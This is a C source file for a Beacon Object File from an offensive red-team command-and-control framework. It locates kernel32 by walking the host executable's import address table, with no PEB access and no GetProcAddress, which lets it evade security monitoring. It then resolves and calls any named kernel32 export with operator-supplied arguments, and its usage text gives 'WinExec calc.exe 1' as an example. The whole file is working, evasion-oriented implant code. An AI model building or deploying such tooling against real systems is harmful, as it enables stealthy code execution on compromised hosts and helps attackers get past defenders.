/*
	This file is part of Black Basalt Beacon.

	Black Basalt Beacon Object file prot is not free software:
	you can't redistribute it and/or modify
	it under the terms of our private License as published by
	the LazyOwn RedTeam, either version 1 of the License, or
	(at your option) any later version.

	Black Basalt Beacon BOF iat_resolve is distributed in the hope that it will be
	useful, but WITHOUT ANY WARRANTY; without even the implied warranty of
	MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
	License for more details.

	You should have received a copy of the License
	along with Black Basalt Beacon BOF iat_resolve.  If not, see <https://lazyown.ct.ws/>.

	Copyright (c) LazyOwn RedTeam 2025. All rights reserved.

	iat_resolve.c - resolve kernel32 by walking the host EXE's IAT (no PEB,
	no GetProcAddress), then resolve one kernel32 export and call it.
	Adapted from "No PEB, No Problem: Walking the IAT Straight to Kernel32".

	Phase 1: host base via __imp_GetModuleHandleA(NULL); walk import
	descriptors for kernel32.dll; validate every IAT thunk (MZ backward
	scan + containment + export name == kernel32.dll).
	Phase 2: parse kernel32's export table; resolve the requested export
	(case-insensitive), following forwarders.
	Phase 3: call it through a generic pointer with up to four arguments.

	Args protocol: token[0]=export name; token[1..4]=arguments. An all-digit
	token is passed as an integer, anything else as a NUL-terminated string
:pointer into the token buffer. No args -> diagnostic mode.

	Build: x86_64-w64-mingw32-gcc -c -fno-stack-protector -s -O2 -masm=intel
	iat_resolve.c -o iat_resolve.x64.o
*/
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include "beacon.h"

extern PVOID __imp_GetModuleHandleA;

#define DOS_ELFANEW            0x3C
#define NT_SIZEOFCODEOFF       0x50
#define NT_EXPORT_DD           0x88
#define NT_IMPORT_DD           0x90
#define IID_NAME               0x0C
#define IID_FIRSTTHUNK         0x10
#define IID_SIZE               0x14
#define IED_NAME               0x0C
#define IED_NUMNAMES           0x18
#define IED_ADDROFFUNCS        0x1C
#define IED_ADDRNAMES          0x20
#define IED_ADDRORDINALS       0x24

#define MAX_THUNKS             0x4000
#define MAX_MZ_PAGES           0x1000
#define MAX_FORWARD_DEPTH      8
#define MAX_TOKENS             8
#define MAX_TOKEN_LEN          64
#define MAX_ARGS               4


#define DIAG_NO_HOST           0x11
#define DIAG_NO_IMPORT_DIR     0x12
#define DIAG_NO_KERNEL32_DESC  0x13
#define DIAG_NO_IAT            0x14
#define DIAG_IAT_EXHAUSTED     0x15
#define DIAG_EXPORT_NOT_FOUND  0x16
#define DIAG_NO_EXPORT_DIR     0x17
#define DIAG_NO_NAMES          0x18

typedef unsigned long long (*gen_fn)(unsigned long long, unsigned long long,
                                     unsigned long long, unsigned long long);

typedef struct {
	unsigned long long base;
	unsigned int *names;
	unsigned short *ordinals;
	unsigned int *funcs;
	unsigned int count;
} k32_exports_t;

static HMODULE (*g_getmodulehandle)(LPCSTR);

static int fold_eq(const char *a, const char *b)
{
	while (*a && *b) {
		unsigned char ca = (unsigned char)((*a >= 'A' && *a <= 'Z') ? (*a | 0x20) : *a);
		unsigned char cb = (unsigned char)((*b >= 'A' && *b <= 'Z') ? (*b | 0x20) : *b);
		if (ca != cb)
			return 0;
		a++; b++;
	}
	return *a == *b;
}

static int all_digits(const char *s)
{
	if (!*s)
		return 0;
	while (*s) {
		if (*s < '0' || *s > '9')
			return 0;
		s++;
	}
	return 1;
}

static unsigned long long parse_u64(const char *s)
{
	unsigned long long v = 0;
	while (*s) {
		v = v * 10 + (unsigned long long)(*s - '0');
		s++;
	}
	return v;
}

static const char *diag_name(int code)
{
	switch (code) {
	case DIAG_NO_HOST:           return "no host EXE base";
	case DIAG_NO_IMPORT_DIR:     return "host has no import directory";
	case DIAG_NO_KERNEL32_DESC:  return "no kernel32.dll descriptor in host imports";
	case DIAG_NO_IAT:            return "kernel32 descriptor has no IAT";
	case DIAG_IAT_EXHAUSTED:     return "IAT exhausted, kernel32 not validated";
	case DIAG_EXPORT_NOT_FOUND:  return "export not found in kernel32 exports";
	case DIAG_NO_EXPORT_DIR:     return "kernel32 has no export directory";
	case DIAG_NO_NAMES:          return "kernel32 export table has no names";
	default:                     return "unknown";
	}
}

static unsigned long long nt_of(unsigned long long mod)
{
	return mod + *(unsigned int *)(mod + DOS_ELFANEW);
}

static int load_exports(unsigned long long mod, k32_exports_t *e, int *diag)
{
	unsigned long long nt = nt_of(mod);
	unsigned int exp_rva = *(unsigned int *)(nt + NT_EXPORT_DD);
	if (!exp_rva) {
		*diag = DIAG_NO_EXPORT_DIR;
		return 0;
	}
	unsigned long long exp = mod + exp_rva;
	unsigned int count = *(unsigned int *)(exp + IED_NUMNAMES);
	if (!count) {
		*diag = DIAG_NO_NAMES;
		return 0;
	}
	e->base = mod;
	e->names = (unsigned int *)(mod + *(unsigned int *)(exp + IED_ADDRNAMES));
	e->ordinals = (unsigned short *)(mod + *(unsigned int *)(exp + IED_ADDRORDINALS));
	e->funcs = (unsigned int *)(mod + *(unsigned int *)(exp + IED_ADDROFFUNCS));
	e->count = count;
	return 1;
}

static unsigned long long resolve_in_table(const k32_exports_t *e, const char *name)
{
	for (unsigned int i = 0; i < e->count; i++) {
		const char *nm = (const char *)(ULONG_PTR)(e->base + e->names[i]);
		if (fold_eq(nm, name))
			return e->base + e->funcs[e->ordinals[i]];
	}
	return 0;
}

static unsigned long long resolve_export(unsigned long long mod, const char *name,
                                          int depth, int *diag)
{
	k32_exports_t e;
	if (!load_exports(mod, &e, diag))
		return 0;

	unsigned long long fn = resolve_in_table(&e, name);
	if (!fn) {
		*diag = DIAG_EXPORT_NOT_FOUND;
		return 0;
	}

	if (depth >= MAX_FORWARD_DEPTH)
		return fn;

	const unsigned char *fp = (const unsigned char *)fn;
	if ((*fp >= 'a' && *fp <= 'z') || (*fp >= 'A' && *fp <= 'Z')) {
		char module[MAX_TOKEN_LEN];
		char funcname[MAX_TOKEN_LEN];
		int mlen = 0;
		int flen = 0;
		while (*fp) {
			if (*fp == '.') {
				fp++;
				break;
			}
			if (mlen < (int)sizeof(module) - 1)
				module[mlen++] = (char)*fp;
			fp++;
		}
		module[mlen] = 0;
		if (mlen == 0)
			return fn;
		while (*fp && flen < (int)sizeof(funcname) - 1) {
			funcname[flen++] = (char)*fp;
			fp++;
		}
		funcname[flen] = 0;
		if (!funcname[0])
			return fn;
		unsigned long long modbase = (unsigned long long)g_getmodulehandle(module);
		if (modbase) {
			unsigned long long mfn = resolve_export(modbase, funcname, depth + 1, diag);
			if (mfn)
				return mfn;
		}
	}
	return fn;
}

static unsigned long long find_kernel32_base(unsigned long long host, int *diag)
{
	if (!host) {
		*diag = DIAG_NO_HOST;
		return 0;
	}

	unsigned long long nt = nt_of(host);
	unsigned int import_rva = *(unsigned int *)(nt + NT_IMPORT_DD);
	if (!import_rva) {
		*diag = DIAG_NO_IMPORT_DIR;
		return 0;
	}

	unsigned long long desc = host + import_rva;
	for (int d = 0; d < MAX_THUNKS; d++) {
		unsigned int name_rva = *(unsigned int *)(desc + IID_NAME);
		if (!name_rva)
			break;
		if (fold_eq((const char *)(host + name_rva), "kernel32.dll")) {
			unsigned int iat_rva = *(unsigned int *)(desc + IID_FIRSTTHUNK);
			if (!iat_rva) {
				*diag = DIAG_NO_IAT;
				return 0;
			}
			unsigned long long iat = host + iat_rva;
			for (int t = 0; t < MAX_THUNKS; t++) {
				unsigned long long thunk_addr = iat + (unsigned long long)t * 8;
				unsigned long long thunk = *(unsigned long long *)(ULONG_PTR)thunk_addr;
				if (thunk < 0x10000)
					break;

				unsigned long long cand = thunk & ~0xFFFULL;
				int mz_ok = 0;
				for (int p = 0; p < MAX_MZ_PAGES; p++) {
					if (*(unsigned short *)(ULONG_PTR)cand == 0x5A4D) {
						mz_ok = 1;
						break;
					}
					cand -= 0x1000;
				}
				if (!mz_ok)
					continue;

				unsigned long long c_nt = nt_of(cand);
				unsigned long long size_of_image = *(unsigned int *)(ULONG_PTR)(c_nt + NT_SIZEOFCODEOFF);
				if (thunk < cand || thunk >= cand + size_of_image)
					continue;

				unsigned int exp_rva = *(unsigned int *)(ULONG_PTR)(c_nt + NT_EXPORT_DD);
				if (!exp_rva)
					continue;
				unsigned long long exp = cand + exp_rva;
				unsigned int exp_name_rva = *(unsigned int *)(ULONG_PTR)(exp + IED_NAME);
				if (!exp_name_rva)
					continue;
				if (fold_eq((const char *)(ULONG_PTR)(cand + exp_name_rva), "kernel32.dll") ||
				    fold_eq((const char *)(ULONG_PTR)(cand + exp_name_rva), "kernelbase.dll"))
					return cand;
			}
			*diag = DIAG_IAT_EXHAUSTED;
			return 0;
		}
		desc += IID_SIZE;
	}

	*diag = DIAG_NO_KERNEL32_DESC;
	return 0;
}

static void print_diag(unsigned long long k32)
{
	k32_exports_t e;
	int diag = 0;
	if (!load_exports(k32, &e, &diag)) {
		BeaconPrintf(CALLBACK_ERROR, "[IAT][-] diag 0x%02X\n", diag);
		return;
	}
	BeaconPrintf(CALLBACK_OUTPUT, "[IAT][+] kernel32 base 0x%llX, exports %u\n",
	             k32, e.count);
	unsigned long long winexec = resolve_in_table(&e, "WinExec");
	unsigned long long tick = resolve_in_table(&e, "GetTickCount64");
	BeaconPrintf(CALLBACK_OUTPUT, "[IAT][*] WinExec -> 0x%llX\n", winexec);
	BeaconPrintf(CALLBACK_OUTPUT, "[IAT][*] GetTickCount64 -> 0x%llX\n", tick);
	BeaconPrintf(CALLBACK_OUTPUT, "[IAT][*] usage: <ExportName> [arg1] [arg2] [arg3] [arg4]\n");
	BeaconPrintf(CALLBACK_OUTPUT, "[IAT][*] example: WinExec calc.exe 1 | GetTickCount64\n");
}

static int parse_tokens(const char *args, char tokens[MAX_TOKENS][MAX_TOKEN_LEN],
                        int *ntok)
{
	int n = 0;
	int i = 0;
	*ntok = 0;
	if (!args)
		return 0;
	while (args[i] && n < MAX_TOKENS) {
		while (args[i] == ' ' || args[i] == ',' || args[i] == '\t')
			i++;
		if (!args[i])
			break;
		int len = 0;
		while (args[i] && args[i] != ' ' && args[i] != ',' && args[i] != '\t' &&
		       len < MAX_TOKEN_LEN - 1) {
			tokens[n][len++] = args[i++];
		}
		tokens[n][len] = 0;
		n++;
		*ntok = n;
	}
	return n;
}

void go(char *args, int alen)
{
	char tokens[MAX_TOKENS][MAX_TOKEN_LEN];
	int ntok = 0;
	unsigned long long a[MAX_ARGS + 1];
	int na = 0;
	int diag = 0;

	(void)alen;
	parse_tokens(args, tokens, &ntok);

	g_getmodulehandle = (HMODULE(WINAPI *)(LPCSTR))__imp_GetModuleHandleA;

	unsigned long long host = (unsigned long long)(PVOID)g_getmodulehandle(NULL);
	unsigned long long k32 = find_kernel32_base(host, &diag);
	if (!k32) {
		BeaconPrintf(CALLBACK_ERROR, "[IAT][-] diag 0x%02X: %s\n", diag,
		             diag_name(diag));
		return;
	}

	BeaconPrintf(CALLBACK_OUTPUT, "[IAT][+] kernel32 base 0x%llX found via IAT walk\n",
	             k32);

	if (ntok == 0) {
		print_diag(k32);
		return;
	}

	unsigned long long fn = resolve_export(k32, tokens[0], 0, &diag);
	if (!fn) {
		BeaconPrintf(CALLBACK_ERROR, "[IAT][-] export '%s' not resolved (diag 0x%02X)\n",
		             tokens[0], diag);
		return;
	}
	BeaconPrintf(CALLBACK_OUTPUT, "[IAT][+] resolved %s -> 0x%llX\n", tokens[0], fn);

	for (int i = 1; i < ntok && na < MAX_ARGS; i++) {
		if (all_digits(tokens[i])) {
			a[na++] = parse_u64(tokens[i]);
		} else {
			a[na++] = (unsigned long long)(PVOID)tokens[i];
		}
	}
	while (na < MAX_ARGS)
		a[na++] = 0;

	gen_fn call = (gen_fn)fn;
	unsigned long long ret = call(a[0], a[1], a[2], a[3]);
	BeaconPrintf(CALLBACK_OUTPUT, "[IAT][+] %s returned 0x%llX\n", tokens[0], ret);
}